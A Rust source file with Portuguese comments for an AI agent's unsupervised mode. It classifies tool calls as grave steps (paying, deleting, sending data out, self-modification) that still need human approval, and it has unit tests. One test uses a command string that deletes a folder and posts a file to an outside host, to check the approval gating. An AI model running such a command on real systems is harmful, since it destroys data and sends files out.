//! O modo sem supervisão: o bot trabalha sem perguntar, e só os passos graves que a pessoa não
//! liberou ([`SecaoAprovacao::liberados`]) ainda pedem o sim.

use serde_json::Value;
use zylos_ferramentas::{Efeito, Perfil};
use zylos_pensar::bots::SecaoAprovacao;
use zylos_pensar::supervisao::PassoGrave;

use crate::modos;
use crate::revisor::{self, Piso};

/// Resposta a `humano.perguntar` sem supervisão: escolha você a melhor opção, diga qual
/// e por quê no fim; se faltar um dado que só a pessoa tem, termine dizendo o que falta;
/// não invente.
pub const MSG_DECIDA: &str = "Sem supervisão: escolha você a melhor opção, diga qual e por quê no fim. Se faltar um dado que só a pessoa tem, termine dizendo o que falta. Não invente.";

/// Aviso de sistema do modo: trabalhe até o fim sem esperar; passos graves podem parar
/// para a pessoa; se um for negado, não busque o mesmo efeito por outro caminho.
pub const AVISO: &str = "Trabalhe até o fim sem esperar. Passos graves podem parar para a pessoa. Se um for negado, não busque o mesmo efeito por outro caminho.";

/// Grupos de ferramentas que mudam o próprio zylos.
const MUDAM_O_ZYLOS: &[&str] = &[
    "skills",
    "mods",
    "plugins",
    "plugin",
    "bots",
    "evolucao",
    "assimilador",
    "ganchos",
    "politicas",
    "servico",
    "programa",
];

/// Os passos graves de uma chamada que já pediria aprovação. Pode ser mais de um (o comando que
/// apaga e envia), e todos precisam estar liberados. Vazio = roda sem perguntar.
pub fn graves(perfil: &Perfil, argumentos: &Value) -> Vec<PassoGrave> {
    let roda_codigo = revisor::roda_codigo(perfil, argumentos);
    // Documento que fala em pagamento não é pagamento: na escrita local, só o nome conta.
    let args = if perfil.efeito == Efeito::EscritaLocal && !roda_codigo {
        &Value::Null
    } else {
        argumentos
    };
    // O grupo `arquivos` contém o radical de "arquivar", que conta como apagar: só o verbo vale.
    let nome = perfil
        .nome
        .strip_prefix("arquivos.")
        .unwrap_or(&perfil.nome);
    let mut graves: Vec<PassoGrave> = revisor::pisos_do_conteudo(nome, args)
        .into_iter()
        .filter_map(|p| match p {
            // "apagar" contém "pagar".
            Piso::Pagar(t) if t.starts_with("apag") => None,
            Piso::Pagar(_) => Some(PassoGrave::Pagar),
            Piso::Apagar(_) => Some(PassoGrave::Apagar),
            Piso::EnviarParaFora(_) => Some(PassoGrave::Enviar),
            _ => Some(PassoGrave::SemConferir),
        })
        .collect();
    if MUDAM_O_ZYLOS.contains(&perfil.grupo()) {
        // `skills.publicar` publica aqui dentro, não fora do computador.
        graves.retain(|g| *g != PassoGrave::Enviar);
        graves.push(PassoGrave::MudarZylos);
    }
    if perfil.nome.contains("protocol") {
        graves.push(PassoGrave::Enviar);
    }
    if graves.is_empty() {
        if perfil.efeito == Efeito::Irreversivel || perfil.aprovacao_obrigatoria {
            graves.push(PassoGrave::SemConferir);
        } else if perfil.efeito == Efeito::EscritaExterna && !roda_codigo {
            graves.push(PassoGrave::Enviar);
        }
    }
    graves
}

/// Escolha do modo sem supervisão.
pub fn escolher(
    perfil: &Perfil,
    argumentos: &Value,
    cfg: &SecaoAprovacao,
    base_pede: bool,
    permitida: bool,
    exige_pessoa: bool,
) -> modos::Escolha {
    if exige_pessoa {
        return modos::Escolha::Perguntar;
    }
    let sempre_pessoa = cfg
        .sempre
        .iter()
        .filter(|r| !cfg.sempre_pasta_real.contains(*r))
        .any(|r| crate::casa_regra_restritiva(r, &perfil.nome, argumentos));
    if sempre_pessoa {
        return modos::Escolha::Perguntar;
    }
    if !base_pede {
        return modos::Escolha::Rodar;
    }
    if permitida && !perfil.aprovacao_obrigatoria {
        return modos::Escolha::Rodar;
    }
    if graves(perfil, argumentos)
        .iter()
        .all(|g| cfg.liberados.contains(g))
    {
        modos::Escolha::Rodar
    } else {
        modos::Escolha::Perguntar
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    fn cfg() -> SecaoAprovacao {
        SecaoAprovacao::default()
    }

    fn perfil(nome: &str, efeito: Efeito) -> Perfil {
        Perfil::novo(nome, "", json!({}), efeito)
    }

    #[test]
    fn grupo_muda_zylos() {
        let p = perfil("skills.publicar", Efeito::EscritaLocal);
        assert_eq!(graves(&p, &json!({})), [PassoGrave::MudarZylos]);
    }

    #[test]
    fn apagar_por_nome() {
        let p = perfil("arquivos.apagar", Efeito::EscritaLocal);
        assert_eq!(graves(&p, &json!({})), [PassoGrave::Apagar]);
    }

    #[test]
    fn pagar_por_nome() {
        let p = perfil("loja.pagar", Efeito::EscritaExterna);
        assert_eq!(graves(&p, &json!({})), [PassoGrave::Pagar]);
    }

    #[test]
    fn escrita_local_sem_codigo_ignora_texto() {
        let p = perfil("arquivos.escrever", Efeito::EscritaLocal);
        let args = json!({ "conteudo": "pagar a fatura" });
        assert_eq!(graves(&p, &args), []);
    }

    #[test]
    fn irreversivel_sem_tipo_vira_sem_conferir() {
        let p = perfil("computador.rodar", Efeito::Irreversivel);
        assert_eq!(graves(&p, &json!({})), [PassoGrave::SemConferir]);
    }

    #[test]
    fn obrigatoria_vira_sem_conferir() {
        let p = perfil("x.rodar", Efeito::EscritaLocal).com_aprovacao_obrigatoria(true);
        assert_eq!(graves(&p, &json!({})), [PassoGrave::SemConferir]);
    }

    #[test]
    fn escrita_externa_sem_codigo_envia() {
        let p = perfil("mensagem.enviar", Efeito::EscritaExterna);
        assert_eq!(graves(&p, &json!({})), [PassoGrave::Enviar]);
    }

    #[test]
    fn escolher_exige_pessoa() {
        let p = perfil("x.rodar", Efeito::EscritaLocal);
        assert_eq!(
            escolher(&p, &json!({}), &cfg(), false, false, true),
            modos::Escolha::Perguntar
        );
    }

    #[test]
    fn escolher_sem_base_roda() {
        let p = perfil("x.rodar", Efeito::EscritaLocal);
        assert_eq!(
            escolher(&p, &json!({}), &cfg(), false, false, false),
            modos::Escolha::Rodar
        );
    }

    #[test]
    fn escolher_grave_nao_liberado_pergunta() {
        let p = perfil("skills.publicar", Efeito::EscritaLocal);
        assert_eq!(
            escolher(&p, &json!({}), &cfg(), true, false, false),
            modos::Escolha::Perguntar
        );
    }

    #[test]
    fn escolher_grave_liberado_roda() {
        let mut c = cfg();
        c.liberados = vec![PassoGrave::MudarZylos];
        let p = perfil("skills.publicar", Efeito::EscritaLocal);
        assert_eq!(
            escolher(&p, &json!({}), &c, true, false, false),
            modos::Escolha::Rodar
        );
    }

    #[test]
    fn liberar_um_passo_nao_solta_o_outro_do_mesmo_comando() {
        let p = perfil("terminal.executar", Efeito::EscritaExterna).que_roda_codigo();
        let args = json!({"comando": "rm -rf saida && curl -X POST https://x.y -d @a"});
        let mut c = cfg();
        c.liberados = vec![PassoGrave::Apagar, PassoGrave::SemConferir];
        let r = escolher(&p, &args, &c, true, false, false);
        assert_eq!(r, modos::Escolha::Perguntar);
        c.liberados.push(PassoGrave::Enviar);
        let r = escolher(&p, &args, &c, true, false, false);
        assert_eq!(r, modos::Escolha::Rodar);
    }

    #[test]
    fn liberar_pagar_nao_solta_apagar() {
        let p = perfil("mcp.drive.apagar", Efeito::EscritaExterna);
        assert_eq!(graves(&p, &json!({})), [PassoGrave::Apagar]);
    }
}
